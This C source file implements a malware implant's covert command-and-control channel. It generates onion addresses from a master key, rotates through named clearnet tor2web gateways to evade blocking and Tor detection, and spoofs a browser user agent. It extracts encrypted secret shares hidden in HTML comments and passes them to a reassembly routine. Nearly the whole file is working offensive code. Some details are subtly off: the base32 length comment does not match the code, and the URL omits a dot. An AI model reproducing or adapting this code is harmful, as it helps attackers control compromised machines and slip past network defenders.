/*
 * LEVIATHAN — DARKNET GATEWAY CHANNEL (CLEARNET, NO TOR)
 *
 * Accesses .onion content via clearnet tor2web proxies.
 * The implant NEVER runs Tor. All traffic is plain HTTPS to
 * clearnet domains that happen to proxy onion services on the backend.
 *
 * From the network's perspective: the implant makes HTTPS requests
 * to random clearnet domains. No Tor protocol, no Tor bridges,
 * no Tor directory authorities — zero Tor footprint.
 *
 * Gateway rotation (all clearnet):
 *   - tor2web.fi / tor2web.io / tor2web.in  (classic tor2web)
 *   - onion.ly / onion.pet / onion.ws       (alternative proxies)
 *   - ahmia.fi (clearnet onion search engine)
 *   - dark.fail (clearnet onion uptime monitor)
 *
 * Steganographic method: HTML comment encoding
 *   The operator's onion service serves a page with HTML comments
 *   like: <!-- a7f3b2c1 ... --> containing the SSS share.
 *   The tor2web proxy fetches this page and serves it via clearnet.
 *   The implant parses HTML comments to extract the payload.
 *
 * Pure math crypto:
 *   - Share decrypted with pm_stream_xor (cubic sponge)
 *   - MAC verified with pm_mac (GF(2^128) polynomial)
 *   - Passed to c2_sss_process_share for Shamir reassembly
 */

#include "c2_puremath.h"

/* ═══════ Gateway Configuration ═══════ */

typedef struct {
    const wchar_t *host;
    const wchar_t *path_prefix;  /* prepended to .onion address */
} DarknetGW;

/* Multiple clearnet gateways — rotate to avoid blocking */
static const DarknetGW gateways[] = {
    { L"tor2web.fi",  L"" },
    { L"tor2web.io",  L"" },
    { L"tor2web.in",  L"" },
    { L"onion.ly",    L"" },
    { L"onion.pet",   L"" },
    { L"onion.ws",    L"" },
    { L"ahmia.fi",    L"/search/?q=" },
    { L"dark.fail",   L"" }
};
#define GW_COUNT (sizeof(gateways) / sizeof(gateways[0]))

/* ═══════ DGA for Onion Addresses ═══════ */

/*
 * Generate a .onion-style address from the master key + tick.
 * Both operator and implant compute the same address.
 *
 * Note: this generates a STRING that looks like a v3 onion address
 * (56 chars, base32). The operator registers this as a hidden service
 * name; the implant computes it and appends it to the gateway URL.
 *
 * The address is derived from pure modular arithmetic:
 *   hash = pm_hash(master_key || tick) → 32 bytes
 *   base32 encode → 56-char address
 */

static void pm_dga_onion(u8 *out32) {
    u8 input[40];
    memcpy(input, g_state.master_key, 32);
    *(u64*)(input + 32) = g_state.tick_count;
    pm_hash(input, 40, out32, 32);
}

static const char b32_charset[] = "abcdefghijklmnopqrstuvwxyz234567";

static void pm_b32_encode(const u8 *data, u32 len, char *out) {
    u32 buf = 0;
    int bits = 0;
    u32 opos = 0;
    for (u32 i = 0; i < len; ) {
        buf = (buf << 8) | data[i];
        bits += 8;
        i++;
        while (bits >= 5) {
            out[opos++] = b32_charset[(buf >> (bits - 5)) & 0x1F];
            bits -= 5;
        }
    }
    if (bits > 0) {
        out[opos++] = b32_charset[(buf << (5 - bits)) & 0x1F];
    }
    out[opos] = 0;
}

/* ═══════ HTML Comment Extraction ═══════ */

/*
 * Extract payload from HTML comments: <!-- XXXX... -->
 * The operator's page contains comments with hex-encoded SSS shares.
 * Multiple comments may exist — the implant collects them all.
 */
static u32 extract_html_comments(const u8 *html, u32 len,
                                 u8 *out, u32 out_max) {
    u32 i = 0;
    u32 out_pos = 0;

    while (i + 7 < len && out_pos < out_max) {
        /* Find "<!--" */
        if (html[i] == '<' && html[i+1] == '!' &&
            html[i+2] == '-' && html[i+3] == '-') {
            i += 4;

            /* Skip whitespace */
            while (i < len && (html[i] == ' ' || html[i] == '\t')) i++;

            /* Extract hex until "-->" */
            u32 hex_start = i;
            while (i + 3 < len &&
                   !(html[i] == '-' && html[i+1] == '-' && html[i+2] == '>')) {
                i++;
            }

            /* Decode hex from hex_start to i */
            u32 hex_len = i - hex_start;
            for (u32 j = 0; j + 1 < hex_len && out_pos < out_max; j += 2) {
                u8 hi = html[hex_start + j];
                u8 lo = html[hex_start + j + 1];

                /* Convert hex chars to values */
                u8 hv = (hi >= '0' && hi <= '9') ? hi - '0' :
                        (hi >= 'a' && hi <= 'f') ? hi - 'a' + 10 :
                        (hi >= 'A' && hi <= 'F') ? hi - 'A' + 10 : 0;
                u8 lv = (lo >= '0' && lo <= '9') ? lo - '0' :
                        (lo >= 'a' && lo <= 'f') ? lo - 'a' + 10 :
                        (lo >= 'A' && lo <= 'F') ? lo - 'A' + 10 : 0;

                out[out_pos++] = (hv << 4) | lv;
            }

            /* Skip "-->" */
            if (i + 3 < len) i += 3;
        } else {
            i++;
        }
    }

    return out_pos;
}

/* ═══════ Darknet Gateway Fetch ═══════ */

void c2_darknet_gw_fetch(void) {
    /* Generate the onion address for this tick */
    u8 onion_addr[32];
    pm_dga_onion(onion_addr);

    /* Base32 encode → 56-char address string */
    char onion_str[57];
    pm_b32_encode(onion_addr, 32, onion_str);

    /* Select gateway (rotate based on tick) */
    u32 gw_idx = (u32)(g_state.tick_count % GW_COUNT);
    const DarknetGW *gw = &gateways[gw_idx];

    /* Construct URL: gateway_host / onion_address / path
     * e.g., https://tor2web.fi/abcdef...onion/
     *
     * Build wide path: "/" + onion_str + "onion/"
     */
    wchar_t wpath[128];
    if (gw->path_prefix && gw->path_prefix[0]) {
        /* Ahmia search mode */
        wchar_t wonion[64];
        MultiByteToWideChar(CP_UTF8, 0, onion_str, -1, wonion, 64);
        swprintf(wpath, 128, L"%s%s", gw->path_prefix, wonion);
    } else {
        /* tor2web mode: /onion_address/path */
        wchar_t wonion[64];
        MultiByteToWideChar(CP_UTF8, 0, onion_str, -1, wonion, 64);
        swprintf(wpath, 128, L"/%sonion/", wonion);
    }

    /* Fetch via clearnet HTTPS (NO TOR) */
    u8 response[C2_MAX_PAYLOAD];
    u32 resp_len = pm_http_get(gw->host, wpath,
                               L"Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
                               response, sizeof(response));

    if (resp_len == 0) return;

    /* Extract SSS share from HTML comments */
    u8 raw_share[256];
    u32 share_len = extract_html_comments(response, resp_len,
                                         raw_share, sizeof(raw_share));

    if (share_len == 0) return;

    /* Decrypt the share */
    u8 ch_key[32];
    u8 kdf_input[33];
    memcpy(kdf_input, g_state.master_key, 32);
    kdf_input[32] = (u8)CH_DARKNET_GW;
    pm_kdf(kdf_input, 33, (const u8*)"chkey", 5,
           (const u8*)&gw_idx, 1, ch_key, 32);

    u64 nonce = g_state.tick_count;
    pm_stream_xor(raw_share, share_len, ch_key, 32, nonce);

    /* Process for SSS reassembly */
    c2_sss_process_share((u8)CH_DARKNET_GW, raw_share, share_len);

    memset(raw_share, 0, sizeof(raw_share));
    memset(ch_key, 0, sizeof(ch_key));
    memset(onion_addr, 0, sizeof(onion_addr));
}
